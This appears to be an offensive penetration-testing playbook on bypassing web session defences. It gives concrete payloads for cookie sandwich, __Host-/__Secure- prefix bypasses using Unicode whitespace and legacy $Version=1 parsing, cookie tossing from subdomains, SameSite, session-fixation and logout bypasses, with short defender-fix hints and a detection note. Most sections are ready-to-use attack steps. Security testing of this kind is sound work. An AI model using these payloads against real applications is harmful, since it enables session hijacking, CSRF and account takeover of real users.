# Session Defense Bypass Playbook — `godmode-session-attacks`

Each technique is tied to the control it defeats and the observable it leaves. Authorized testing only; use isolated test accounts.

---

## 1. Cookie Sandwich — defeat `HttpOnly` (PortSwigger 2025)

| Defeats | How |
|---|---|
| `HttpOnly` (JS can't read the cookie) | abuse legacy RFC2109 cookie parsing so a reflecting endpoint echoes the HttpOnly value between two attacker cookies |

```text
Cookie: param1="start; sessionId=secret; param2=end"
# Server (legacy mode) treats the quoted value as spanning sessionId -> reflected back to attacker.
# Prerequisites: app reflects the crafted cookie; attacker has a read channel (CORS+credentials / same-origin XSS).
# Enabler: $Version=1 cookie switches Tomcat into legacy parse; you must control cookie ORDER in the request.
# Defender fix tell: Rfc6265CookieProcessor (modern) disables this; __Host- prefix breaks the ordering trick.
```

## 2. Cookie Chaos — defeat `__Host-` / `__Secure-` prefixes (Zakhar Fedotkin, PortSwigger, 2025)

```text
# Browser guarantees: __Secure- = Secure from HTTPS; __Host- = Secure, no Domain, Path=/ (MDN Set-Cookie).
# The bypass is a browser/server parsing gap: the BROWSER sees a name that does not start with the
# prefix and lets a subdomain set it; the SERVER trims or re-splits the name and reads it as __Host-*.

# (a) Unicode whitespace before the name (from a subdomain you control):
document.cookie=`${String.fromCodePoint(0x2000)}__Host-sess=INJECTED; Domain=.target.com; Path=/`;
#   on the wire the name starts with bytes E2 80 80 (U+2000). Backends that strip Unicode
#   whitespace from cookie names (e.g. Python str.strip() in Django) see "__Host-sess".
#   PortSwigger's CookiePrefixBypass bambda (author d0ge) automates this U+2000 probe in Repeater.
#   Other code points backends commonly trim: U+0085, U+00A0, U+2000-U+200A, U+2028/2029, U+3000.
# (b) Legacy RFC 2109/2965 splitting on Java stacks (reported in the same research; confirm per target):
document.cookie=`$Version=1,__Host-sess=INJECTED; Domain=.target.com; Path=/x`;
#   a server that honours $Version=1 may split this one cookie into several and accept the forged name.
# Then: duplicate names usually resolve last-wins -> your value replaces the real __Host- cookie
#   (fixation, CSRF double-submit token override, reflected-cookie XSS).
# Older instance: special characters in the name let a non-secure subdomain overwrite secure-context
#   cookies in Firefox < 105 (CVE-2022-40958).
# Proof: a marker value in the overwritten cookie and the server echoing / acting on it. Test the
#   browser too: behaviour differs (Safari rejects some multibyte whitespace in names).
```

## 3. Cookie tossing — overwrite the parent-domain cookie

```text
# From a weak/XSS'd sibling subdomain, set a cookie scoped to the parent:
Set-Cookie: SESSION=attacker; Domain=.target.com; Path=/
# Browser sends BOTH (host-only + domain) cookies; path/domain precedence decides which the app reads.
# Impact: session fixation, CSRF-token overwrite, and OAuth-flow hijack (Snyk 2024 -> IdP ATO;
#   GitPod fixed with the __Host- prefix, CVE-2024-21583).
# Precedence trick: browsers send longer-Path cookies first, so Path=/auth/<idp>/callback (or /api/x)
#   makes the app read the tossed value on that path only while the victim stays logged in elsewhere.
# From the subdomain (JS):
document.cookie="SESSION=<attacker-session>; Domain=.target.com; Path=/auth/callback; Secure"
# Blocked by: __Host- cookies (no Domain, Path=/ only), CSRF tokens bound to the real session.
```

## 4. SameSite bypasses

```text
# SameSite=Lax still sends the cookie on top-level GET navigations and some methods:
- use a GET-based state-change endpoint, or a top-level navigation (window.open / link / form GET)
- method override to turn a "safe" GET into a state change
# SameSite=None requires Secure; if the app sets None without Secure, some browsers drop it -> test actual behaviour.
# Sibling-subdomain requests are same-site -> a subdomain XSS can issue same-site requests.
```

## 5. Fixation precondition bypasses

```text
# App rotates on login (good) but NOT on privilege step-up -> fixate before the step-up.
# App ignores client-supplied ID in the cookie but reads it from the URL/param -> deliver via URL.
# App regenerates the ID but keeps server-side state keyed on the old ID -> old ID still authed.
```

## 6. Logout / revocation bypasses

```text
# Client-only logout: replay the old cookie -> still valid.
# JWT: no denylist -> valid until exp; refresh token not revoked -> re-mint.
# Partial revocation: access token revoked but refresh/remember-me not -> regain access.
# Logout CSRF side-channels: force-logout to drop a victim onto an attacker-fixated session.
```

## Detection note (for the report)
Tie the working bypass to the control it defeated: legacy cookie parsing (sandwich/chaos), broad `Domain` scope (tossing), `SameSite` reliance without CSRF tokens, missing rotation, or client-only logout. A single ID used from two IPs/UAs concurrently, or an authed request succeeding post-logout, is the measurable finding.
